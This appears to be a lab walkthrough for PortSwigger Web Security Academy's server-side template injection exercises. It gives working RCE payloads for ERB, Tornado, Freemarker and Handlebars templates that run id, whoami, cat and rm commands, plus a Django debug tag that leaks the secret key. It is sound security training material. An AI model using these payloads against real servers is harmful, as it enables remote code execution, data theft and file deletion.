# SSTI - PortSwigger Web Security Academy

![SSTI](images/overview/ssti.png)

﷽

## Concept

Server-Side Template Injection (SSTI) occurs when user input is embedded into a server-side template and executed by the template engine. Can lead to RCE, information disclosure, full server compromise. Impact depends on template engine (Jinja2, Freemarker, Handlebars, Twig, ERB, Tornado, Django) and sandbox escape. Prevention: avoid user input in templates, logic-less templates, sandbox engine, strict validation.

---

<details>
<summary>1. Basic server-side template injection</summary>

**Screenshots:**

![Message parameter baseline](images/01-basic-ssti/01-message-parameter-baseline.png)
![Test 7x7 returns 49](images/01-basic-ssti/02-test-7x7-returns-49.png)
![System id RCE](images/01-basic-ssti/03-system-id-rce.png)
![System ls home carlos](images/01-basic-ssti/04-system-ls-home-carlos.png)
![System cat morale txt](images/01-basic-ssti/05-system-cat-morale-txt.png)
![System rm morale txt](images/01-basic-ssti/06-system-rm-morale-txt.png)

Parameter: `message` in `GET /?message=...`

**Payloads:**

```http
# Detection
GET /?message=${7*7} HTTP/2
# Response: 49

# RCE (ERB syntax)
GET /?message=<%= system("id") %> HTTP/2
GET /?message=<%= system("ls /home/carlos") %> HTTP/2
GET /?message=<%= system("cat /home/carlos/morale.txt") %> HTTP/2
GET /?message=<%= system("rm /home/carlos/morale.txt") %> HTTP/2
```

Root cause: User input directly in ERB template without sanitization.

</details>

---

<details>
<summary>2. Basic server-side template injection (code context)</summary>

**Screenshots:**

![Login](images/02-ssti-in-code-context/00-login.png)
![My account preferred name](images/02-ssti-in-code-context/01-my-account-preferred-name.png)
![My account preferred name email](images/02-ssti-in-code-context/02-my-account-preferred-name-name.png)
![Burp user name](images/02-ssti-in-code-context/03-burp-user-name.png)
![Blog author empty user name](images/02-ssti-in-code-context/04-blog-author-empty-user-name.png)
![Burp user first name](images/02-ssti-in-code-context/05-burp-user-first-name.png)
![Blog author peter](images/02-ssti-in-code-context/06-blog-author-peter.png)
![My account preferred name nickname](images/02-ssti-in-code-context/07-my-account-preferred-name-nickname.png)
![Burp user nickname](images/02-ssti-in-code-context/08-burp-user-nickname.png)
![Burp user nickname full request](images/02-ssti-in-code-context/09-burp-user-nickname-full-request.png)
![Blog author nickname](images/02-ssti-in-code-context/10-blog-author-nickname.png)
![Syntax error nickname 7x7](images/02-ssti-in-code-context/11-syntax-error-nickname-7x7.png)
![Inject expression minus 49](images/02-ssti-in-code-context/12-inject-expression-minus-49.png)
![System whoami](images/02-ssti-in-code-context/13-system-whoami.png)
![System ls la home carlos](images/02-ssti-in-code-context/14-system-ls-la-home-carlos.png)
![System cat morale txt](images/02-ssti-in-code-context/15-system-cat-morale-txt.png)
![System rm morale txt](images/02-ssti-in-code-context/16-system-rm-morale-txt.png)

Parameter: `nickname` in profile edit (Tornado template). Reflected in blog author display.

**Payloads:**

```http
# Detection (syntax error confirms)
nickname=7*7
# Error traceback shows tornado.template

# Expression injection
nickname=7*7
# Response: HotdOg-49 (evaluated)

# RCE
nickname={{import os; os.system("whoami")}}
nickname={{import os; os.system("ls -la /home/carlos")}}
nickname={{import os; os.system("cat /home/carlos/morale.txt")}}
nickname={{import os; os.system("rm /home/carlos/morale.txt")}}
```

Root cause: User input in Tornado template code context, Python `os.system` execution.

</details>

---

<details>
<summary>3. Server-side template injection using documentation</summary>

**Screenshots:**

![Lab landing](images/03-identifying-template-engines/01-lab-landing.png)
![Product template preview](images/03-identifying-template-engines/02-product-template-preview.png)
![Template input html preview](images/03-identifying-template-engines/03-template-input-html-preview.png)
![Freemarker debug error execute method](images/03-identifying-template-engines/04-freemarker-debug-error-execute-method.png)
![SSTI detection 7x7 equals 49](images/03-identifying-template-engines/05-ssti-detection-7x7-equals-49.png)
![Freemarker identify assign name](images/03-identifying-template-engines/06-freemarker-identify-assign-name.png)
![RCE id command](images/03-identifying-template-engines/07-rce-id-command.png)
![Whoami carlos](images/03-identifying-template-engines/08-whoami-carlos.png)
![Ls home carlos morale txt](images/03-identifying-template-engines/09-ls-home-carlos-morale-txt.png)
![Cat morale flag](images/03-identifying-template-engines/10-cat-morale-flag.png)
![Rm morale cleanup](images/03-identifying-template-engines/11-rm-morale-cleanup.png)

Endpoint: `/product/template?productid=1` (Freemarker). Template input reflected.

**Payloads:**

```freemarker
# Detection
${7*7}
# Response: 49

# Freemarker-specific identification
<#assign name="freemarker">

# RCE via Execute utility
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}

# File operations
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("whoami")}
${ex("ls /home/carlos")}
${ex("cat /home/carlos/morale.txt")}
${ex("rm /home/carlos/morale.txt")}
```

Root cause: Freemarker `Execute` utility allows arbitrary command execution.

</details>

---

<details>
<summary>4. Server-side template injection in an unknown language with a documented exploit</summary>

**Screenshots:**

![Baseline message out of stock](images/04-exploiting-unknown-template-languages/01-baseline-message-out-of-stock.png)
![Baseline response 200 plain message](images/04-exploiting-unknown-template-languages/02-baseline-response-200-plain-message.png)
![Fingerprint probe handlebars parse error](images/04-exploiting-unknown-template-languages/03-fingerprint-probe-handlebars-parse-error.png)
![URL encode handlebars payload sleep 10](images/04-exploiting-unknown-template-languages/04-url-encode-handlebars-payload-sleep-10.png)
![Exec sleep 10 response 10283 millis](images/04-exploiting-unknown-template-languages/05-exec-sleep-10-response-10283-millis.png)
![Exec cat home carlos morale txt](images/04-exploiting-unknown-template-languages/06-exec-cat-home-carlos-morale-txt.png)
![Exec rm home carlos morale txt](images/04-exploiting-unknown-template-languages/07-exec-rm-home-carlos-morale-txt.png)

Parameter: `message` (Handlebars). Fingerprint probe causes parse error.

**Payloads (Handlebars RCE chain):**

```handlebars
# Detection via fingerprint
{{#with "s" as |string|}}
{{#with "e"}}
{{#with split as |conslist|}}
{{this.pop}}
{{this.push "constructor"}}
{{this.pop}}
{{#with "string".split as |codelist|}}
{{this.pop}}
{{this.push "return require('child_process').exec('sleep 10')"}}
{{/with}}
{{/with}}
{{/with}}
{{/with}}
```

```handlebars
# Read file
{{#with "s" as |string|}}
{{#with "e"}}
{{#with split as |conslist|}}
{{this.pop}}
{{this.push "constructor"}}
{{this.pop}}
{{#with "string".split as |codelist|}}
{{this.pop}}
{{this.push "return require('child_process').exec('cat /home/carlos/morale.txt')"}}
{{/with}}
{{/with}}
{{/with}}
{{/with}}
```

```handlebars
# Delete file
{{#with "s" as |string|}}
{{#with "e"}}
{{#with split as |conslist|}}
{{this.pop}}
{{this.push "constructor"}}
{{this.pop}}
{{#with "string".split as |codelist|}}
{{this.pop}}
{{this.push "return require('child_process').exec('rm /home/carlos/morale.txt')"}}
{{/with}}
{{/with}}
{{/with}}
{{/with}}
```

Response time ~10283ms confirms blind RCE.

Root cause: Handlebars prototype pollution → constructor access → `child_process.exec()` RCE.

</details>

---

<details>
<summary>5. Server-side template injection with information disclosure via user-supplied objects</summary>

**Screenshots:**

![Login content manager](images/05-information-disclosure-user-supplied-objects/01-login-content-manager.png)
![My account content manager](images/05-information-disclosure-user-supplied-objects/02-my-account-content-manager.png)
![Product list snow delivered](images/05-information-disclosure-user-supplied-objects/03-product-list-snow-delivered.png)
![Product detail snow edit template](images/05-information-disclosure-user-supplied-objects/04-product-detail-snow-edit-template.png)
![Edit template product description](images/05-information-disclosure-user-supplied-objects/05-edit-template-product-description.png)
![Fingerprint probe django template syntax error](images/05-information-disclosure-user-supplied-objects/06-fingerprint-probe-django-template-syntax-error.png)
![Debug tag dumps template context](images/05-information-disclosure-user-supplied-objects/07-debug-tag-dumps-template-context.png)
![Settings secret key disclosed](images/05-information-disclosure-user-supplied-objects/08-settings-secret-key-disclosed.png)

Login as `content-manager`, edit product templates (Django template engine).

**Payloads:**

```django
# Fingerprint
{{ 7*7 }}
# Error confirms Django

# Debug tag dumps full context including settings
{% debug %}
```

Response exposes `settings.SECRET_KEY` → can forge session cookies, privilege escalation.

Root cause: Django `{% debug %}` tag exposes full template context including sensitive settings.

</details>

---

<details>
<summary>6. Server-side template injection in a sandboxed environment</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>

---

<details>
<summary>7. Server-side template injection with a custom exploit</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>